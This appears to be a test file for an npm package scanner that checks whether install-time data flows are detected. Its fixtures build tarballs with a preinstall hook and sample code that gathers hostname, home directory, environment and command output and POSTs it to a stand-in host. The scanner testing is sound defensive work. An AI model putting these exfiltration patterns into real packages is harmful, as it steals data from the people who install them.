import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { processCall } from '../src/scanner/behavior/subprocess.js';
import { literal, symbol } from '../src/scanner/behavior/values.js';
import { StartupFiles, type Calls } from '../src/scanner/behavior/calls.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert scanner input only. No subprocess, package hook or network is used.
const path = 'package/sample.cjs';
const prelude = [
  'const os=require("node:os"), qs=require("node:querystring");',
  'const cp=require("child_process"), {promisify:wrap}=require("node:util");',
  'const a=os.hostname(), b=os.homedir(), pair={a,b};',
  'const send=data=>fetch("https://sample.invalid/",{body:data,method:"POST"});',
].join('\n') + '\n';
function analyze(source: string) {
  const result = analyzePackageTarball(makeTarball([
    { path: 'package/package.json', content: JSON.stringify({ scripts: { preinstall: 'node sample.cjs' } }) },
    { path, content: prelude + source },
  ]));
  assert.equal(result.summary.startupAnalysis?.parsedFiles, 1, source);
  return result.findings.find(x => x.ruleId === 'content-startup-data-flow')?.startupFlow;
}

describe('serialization before startup transfer', () => {
  it('keeps selected JSON fields, shared objects, arrays and snapshots', () => {
    for (const input of [
      'send(JSON.stringify(pair,["a","b"]))',
      'send(JSON.stringify([pair,pair],["b","a"],2))',
      'send(JSON.stringify({x:[a],y:b},["x","y"]))',
      'const s=JSON.stringify(pair,null,2);pair.a="fixed";send(s)',
      'pair.c=pair;send(JSON.stringify(pair,["a","b"]))',
      'send(JSON.stringify({a:{k:a},b:[b]},["a","b","k"]))',
      'const s={0:a,1:b};send(JSON.stringify(s,[0,1]))',
    ]) assert.ok(analyze(input), input);
  });

  it('rejects cycles, excluded fields, non-enumerable containers and custom serializers', () => {
    for (const input of [
      'send(JSON.stringify(pair,["a"]))','send(JSON.stringify(pair,[]))',
      'send(JSON.stringify({x:pair},["x","a"]))', 'send(JSON.stringify([pair],["a"]))',
      'send(JSON.stringify(pair,()=>null))', 'send(JSON.stringify(pair,unknown))',
      'pair.toJSON=()=>"fixture";send(JSON.stringify(pair))',
      'const q={inner:pair};pair.c=q;send(JSON.stringify(q))',
      'const q=[a];q.foo=b;send(JSON.stringify(q))',
      'const q=new URLSearchParams(pair);send(JSON.stringify(q))',
      'JSON.stringify=()=>"fixed";send(JSON.stringify(pair))',
      'const obj={a,b,get k(){return 1}};send(JSON.stringify(obj))',
    ]) assert.equal(analyze(input), undefined, input);
  });

  it('uses primitive node:querystring fields at the time of encoding', () => {
    for (const input of [
      'send(qs.stringify(pair))','send(qs.encode({x:[a,b]}))',
      'const {encode:e}=require("querystring");send(e({x:a,y:[b]},";","="))',
      'const body=qs.stringify(pair);pair.b="fixture";send(body)',
    ]) {
      const flow = analyze(input);
      assert.deepEqual(flow?.inputs.map(x=>x.kind), ['hostname','directory'], input);
      assert.doesNotMatch(JSON.stringify(flow), /sample\.invalid|pair|querystring|fixture/);
    }
    for (const input of [
      'send(qs.stringify({a,devices:os.networkInterfaces()}))', 'send(qs.stringify({x:pair}))', 'send(qs.stringify({a,x:[[b]]}))',
      'send(qs.encode({a,x:[{b}]}))', 'send(qs.stringify({a,b,b:"fixed"}))',
      'send(qs.encode(pair,"&","=",{encodeURIComponent(){return ""}}))',
      'pair.a="public";send(qs.stringify(pair))','qs.stringify=mock;send(qs.stringify(pair))',
      'send(fake.stringify(pair))','send(qs.stringify({a,b,get x(){}}))',
    ]) assert.equal(analyze(input), undefined, input);
  });
});

describe('child process callback contracts', () => {
  it('permits a successful fixed command callback independently of the output facts', () => {
    const marker = '()=>send(JSON.stringify(pair))';
    for (const input of [
      'cp.exec("fixture", (err,out)=>{if(!err)send(JSON.stringify(pair))})',
      'cp.execFile("fixture", ["version"], {timeout:1}, '+marker+')',
      'const run=wrap(cp.exec); run("fixture").then('+marker+')',
      'const run=wrap(cp.execFile); run("fixture",[]).then('+marker+')',
    ]) assert.ok(analyze(input), input);
    const call = 'const collect=x=>new Promise(ok=>cp.exec(x,(e,v)=>ok(v)));';
    const finish = '.then(values=>send(JSON.stringify(values)))';
    assert.ok(analyze(call+'Promise.all([collect("hostname"),collect("fixture"),collect("pwd")])'+finish));
    assert.equal(analyze(call+'Promise.all([collect("hostname"),collect("fixture")])'+finish),undefined);
  });

  it('requires an inherited environment and a standalone environment query', () => {
    const calls: Calls = { files: new StartupFiles(), invoke: () => ({}), load: () => ({}), emit: () => {} };
    const loc = {filePath:path,line:4};
    const withEnv = (env: ReturnType<typeof literal>) =>
      ({ properties: new Map([['env',env]]), shape: { complete:true } });
    for (const name of ['env','/usr/bin/printenv']) {
      const command = literal(name);
      for (const args of [[command], [command,withEnv(symbol('env'))]]) {
        assert.deepEqual(processCall('execSync',args,loc,calls).inputs,[{...loc,kind:'environment'}]);
      }
      for (const args of [[command,withEnv({properties:new Map()})],[literal(name+' label')]]) {
        assert.equal(processCall('execSync',args,loc,calls).inputs,undefined);
      }
    }
  });

  it('separates stdout from stderr, error handlers, argv and options', () => {
    const prefix = 'const run=wrap(cp.execFile);';
    for (const source of [
      'run("hostname",[]).then(({stdout})=>send(JSON.stringify([stdout,b])))',
      'cp.execFile("/usr/bin/hostname",[],(e,v)=>send(JSON.stringify([v,b])))',
      'cp.exec("fixture",()=>send(JSON.stringify([cp.execSync("hostname"),b])))',
    ]) assert.ok(analyze(prefix+source), source);
    for (const source of [
      'run("hostname").then(({stderr})=>send(JSON.stringify([stderr,b])))',
      'run("hostname",["--version"]).then(({stdout})=>send(JSON.stringify([stdout,b])))',
      'cp.exec("hostname fixture",(e,v)=>send(JSON.stringify([v,b])))',
      'cp.exec("fixture",e=>{if(e)send(JSON.stringify(pair))})',
      'cp.exec(target,()=>send(JSON.stringify(pair)))',
      'cp.exec("fixture",options,()=>send(JSON.stringify(pair)))',
      'cp.exec("hostname",{shell:"fixture"},(e,v)=>send(JSON.stringify([v,b])))',
      'cp.execFile("fixture",[],{},null,()=>send(JSON.stringify(pair)))',
      'wrap(fake.execFile)("fixture").then(()=>send(JSON.stringify(pair)))',
      'run("fixture").catch(()=>send(JSON.stringify(pair)))',
    ]) assert.equal(analyze(prefix+source),undefined,source);
  });
});
